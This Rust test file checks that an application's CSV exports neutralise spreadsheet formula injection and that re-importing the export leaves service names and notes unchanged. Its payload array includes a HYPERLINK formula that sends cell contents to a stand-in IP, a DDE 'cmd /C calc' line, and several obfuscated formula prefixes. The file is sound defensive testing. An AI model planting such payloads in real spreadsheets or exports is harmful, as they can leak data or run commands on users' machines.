//! Formulas in a table of services that somebody else made: none of them comes out again as one, in
//! whatever file it lands, and what is read back is what was there.

#![allow(clippy::unwrap_used)]

use std::io::{Cursor, Read as _};

use nexmap_app::transfer::{self, Choices, Kind};
use nexmap_model::Document;

const WILD: [&str; 8] = [
    "=HYPERLINK(\"http://192.0.2.9/?x=\"&A1,\"Wiki\")",
    "+cmd|' /C calc'!A0",
    "@SUM(1+1)*Qcmd",
    "-2+3+Qcmd",
    "\t=1+Qcmd",
    "=1+Qcmd\n=2+Qcmd",
    " =1+Qcmd",
    "＝1+Qcmd",
];

/// Cells of a list with commas, as a spreadsheet takes them apart.
fn cells(text: &str) -> Vec<String> {
    let (mut out, mut cell, mut quoted) = (Vec::new(), String::new(), false);
    let mut all = text.trim_start_matches('\u{feff}').chars().peekable();
    while let Some(c) = all.next() {
        match c {
            '"' if quoted && all.peek() == Some(&'"') => {
                all.next();
                cell.push('"');
            }
            '"' => quoted = !quoted,
            ',' | '\n' | '\r' if !quoted => out.push(std::mem::take(&mut cell)),
            c => cell.push(c),
        }
    }
    out.push(cell);
    out
}

fn lists(name: &str, bytes: &[u8]) -> Vec<(String, String)> {
    if bytes.starts_with(b"PK") {
        let mut zip = zip::ZipArchive::new(Cursor::new(bytes)).unwrap();
        let names: Vec<String> = zip.file_names().map(|n| n.unwrap().into_owned()).collect();
        return names
            .iter()
            .flat_map(|name| {
                let mut one = Vec::new();
                zip.by_name(name).unwrap().read_to_end(&mut one).unwrap();
                lists(name, &one)
            })
            .collect();
    }
    let is_list = name.ends_with(".csv");
    is_list.then(|| (name.to_owned(), String::from_utf8(bytes.to_vec()).unwrap())).into_iter().collect()
}

fn design() -> Document {
    let quoted = |t: &str| format!("\"{}\"", t.replace('"', "\"\""));
    let mut table = String::from("Service,Runs on,Needs,Owner,Priority,Status,Notes,Ports,Address\n");
    for (i, wild) in WILD.iter().enumerate() {
        for column in 0..9 {
            let mut row: Vec<String> =
                [format!("Service {i}{column}"), "srv-01".into(), String::new(), "Mia".into(), "1".into()]
                    .into_iter()
                    .chain(["live", "fine", "443", "192.0.2.7"].map(str::to_owned))
                    .collect();
            row[column] = format!("{wild}{}", if column == 0 { format!(" {i}") } else { String::new() });
            table += &(row.iter().map(|c| quoted(c)).collect::<Vec<_>>().join(",") + "\n");
        }
    }
    let mut document = Document::new("Site");
    let preview = nexmap_import::read(table.as_bytes(), Some("services.csv"), &document).unwrap();
    preview.apply(&mut document);
    assert!(document.services.len() > 60, "{}", document.services.len());
    document
}

#[test]
fn no_formula_leaves_in_a_list() {
    let document = design();
    let (mut seen, mut wild) = (0, 0);
    for kind in Kind::all() {
        let choices = Choices { kind, buying: true, ..Choices::default() };
        let Ok(made) = transfer::make_as(&document, &choices) else { continue };
        for (name, text) in lists(&made.file_name, &made.bytes) {
            seen += 1;
            for cell in cells(&text) {
                wild += usize::from(cell.contains("Qcmd") || cell.contains("HYPERLINK"));
                let first = cell.chars().next().unwrap_or('.');
                let is_number = cell.trim().parse::<f64>().is_ok();
                assert!(!"=+-@＝＋－＠".contains(first) || is_number, "{kind:?}, {name}: {cell:?}");
            }
        }
    }
    println!("{seen} lists, {wild} cells");
    assert!(seen > 3 && wild > 20, "{seen} {wild}");
}

/// What a list says of them is read again as it was, and a second time changes nothing.
#[test]
fn they_come_back_as_they_were() {
    let document = design();
    let choices = Choices { kind: Kind::Services, ..Choices::default() };
    let made = transfer::make_as(&document, &choices).unwrap();
    let mut again = document.clone();
    let preview = nexmap_import::read(&made.bytes, Some("services.csv"), &again).unwrap();
    let changes: Vec<String> = preview.changes.iter().map(|c| format!("{c:?}")).collect();
    preview.apply(&mut again);
    let names = |d: &Document| d.services.iter().map(|s| s.name.clone()).collect::<Vec<_>>();
    assert_eq!(names(&document), names(&again), "{:#?}", &changes[..changes.len().min(4)]);
    let notes = |d: &Document| d.services.iter().map(|s| s.notes.clone()).collect::<Vec<_>>();
    assert_eq!(notes(&document), notes(&again));
}
